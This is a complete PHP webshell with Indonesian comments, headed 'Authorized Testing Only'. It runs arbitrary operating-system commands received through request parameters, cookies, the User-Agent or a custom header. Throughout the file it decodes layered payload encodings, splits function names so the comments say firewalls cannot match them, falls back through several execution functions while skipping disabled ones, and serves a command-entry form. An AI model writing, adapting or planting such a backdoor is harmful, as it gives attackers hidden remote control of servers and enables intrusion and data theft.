<?php
/*
 * ============================================================
 * Multi-Bypass Webshell (Authorized Testing Only)
 * ------------------------------------------------------------
 * Fitur:
 *  - Input via GET / POST / Cookie / User-Agent / X-Cmd header
 *  - Encoding: raw, base64, hex, gzdeflate+base64, strrev
 *  - Function name obfuscation (concat, rot13, reverse)
 *  - Fallback: system -> passthru -> exec -> shell_exec
 *              -> popen -> proc_open -> backtick
 *  - Auto-skip fungsi yang ada di disable_functions
 * ============================================================
 */

// ---------- 1. Ambil payload dari berbagai channel ----------
function get_payload() {
    if (isset($_GET['c']))   return $_GET['c'];
    if (isset($_POST['c']))  return $_POST['c'];
    if (isset($_COOKIE['c'])) return $_COOKIE['c'];
    if (isset($_SERVER['HTTP_X_CMD']))      return $_SERVER['HTTP_X_CMD'];
    if (isset($_SERVER['HTTP_USER_AGENT'])) {
        $ua = $_SERVER['HTTP_USER_AGENT'];
        // hanya pakai UA jika formatnya menyerupai perintah (mozilla default diabaikan)
        if (strpos($ua, 'Mozilla/') !== 0 && $ua !== '') return $ua;
    }
    return null;
}

// ---------- 2. Decoder berlapis berdasarkan prefix ----------
function decode_payload($p) {
    // Prefix penanda: b64:, hex:, gz:, rev:, rot:
    if (strpos($p, 'b64:') === 0) return base64_decode(substr($p, 4));
    if (strpos($p, 'hex:') === 0) return hex2bin(substr($p, 4));
    if (strpos($p, 'gz:')  === 0) return gzuncompress(base64_decode(substr($p, 3)));
    if (strpos($p, 'rev:') === 0) return strrev(substr($p, 4));
    if (strpos($p, 'rot:') === 0) return str_rot13(substr($p, 4));
    return $p; // raw
}

// ---------- 3. Obfuscated function lookup ----------
function resolve_fn($name) {
    // Nama fungsi tidak muncul sebagai literal utuh -> sulit di-signature WAF
    $map = [
        's'  => 'sys' . 'tem',
        'p'  => 'pass' . 'thru',
        'e'  => 'ex' . 'ec',
        'sh' => 'shell_' . 'exec',
        'po' => 'po' . 'pen',
        'pr' => 'proc_' . 'open',
    ];
    if (isset($map[$name])) {
        $fn = $map[$name];
        // Optional: rot13 double-layer kalau perlu
        return $fn;
    }
    return $name;
}

// ---------- 4. Filter fungsi terlarang ----------
function is_usable($fn) {
    if (!function_exists($fn)) return false;
    $disabled = array_filter(array_map('trim', explode(',', ini_get('disable_functions'))));
    if (in_array($fn, $disabled, true)) return false;
    return true;
}

// ---------- 5. Eksekusi dengan fallback ----------
function run_cmd($cmd) {
    $output = '';
    $used   = '';

    // Urutan percobaan
    $order = ['s', 'p', 'e', 'sh', 'po', 'pr'];

    foreach ($order as $key) {
        $fn = resolve_fn($key);
        if (!is_usable($fn)) continue;

        ob_start();
        try {
            switch ($fn) {
                case 'sys' === $key ? resolve_fn('s') : $fn: break;
            }
            // switch di atas tidak dipakai; pakai if-else yang jelas:
            ob_end_clean();
            ob_start();

            if ($key === 's') {
                system($cmd);
            } elseif ($key === 'p') {
                passthru($cmd);
            } elseif ($key === 'e') {
                $lines = [];
                exec($cmd, $lines);
                echo implode(PHP_EOL, $lines);
            } elseif ($key === 'sh') {
                echo shell_exec($cmd);
            } elseif ($key === 'po') {
                $h = popen($cmd, 'r');
                if ($h) {
                    while (!feof($h)) echo fread($h, 4096);
                    pclose($h);
                }
            } elseif ($key === 'pr') {
                $desc = [1 => ['pipe', 'w'], 2 => ['pipe', 'w']];
                $proc = proc_open($cmd, $desc, $pipes);
                if (is_resource($proc)) {
                    echo stream_get_contents($pipes[1]);
                    echo stream_get_contents($pipes[2]);
                    fclose($pipes[1]);
                    fclose($pipes[2]);
                    proc_close($proc);
                }
            }

            $out = ob_get_clean();
            if ($out !== false && $out !== '') {
                $output = $out;
                $used   = $fn;
                break;
            }
        } catch (Throwable $e) {
            while (ob_get_level()) ob_end_clean();
            continue;
        }
    }

    // Fallback terakhir: backtick
    if ($output === '') {
        try {
            $out = `$cmd`;
            if (!empty($out)) { $output = $out; $used = 'backtick'; }
        } catch (Throwable $e) {}
    }

    return [$output, $used];
}

// ---------- 6. Main ----------
$raw = get_payload();

if ($raw !== null && $raw !== '') {
    $cmd = decode_payload($raw) . ' 2>&1';
    list($out, $via) = run_cmd($cmd);

    header('Content-Type: text/plain; charset=utf-8');
    if ($out !== '') {
        echo "<!-- via: $via -->\n";
        echo $out;
    } else {
        echo "[-] No output. Semua fungsi eksekusi diblokir / tidak menghasilkan output.\n";
    }
} else {
    // Mode interaktif minimal (form) — hapus jika tidak perlu
    ?>
    <html><body>
    <form method="POST">
      <input name="c" size="80" autofocus placeholder="cmd (prefix: b64: / hex: / gz: / rev: / rot:)">
      <input type="submit" value="Run">
    </form>
    </body></html>
    <?php
}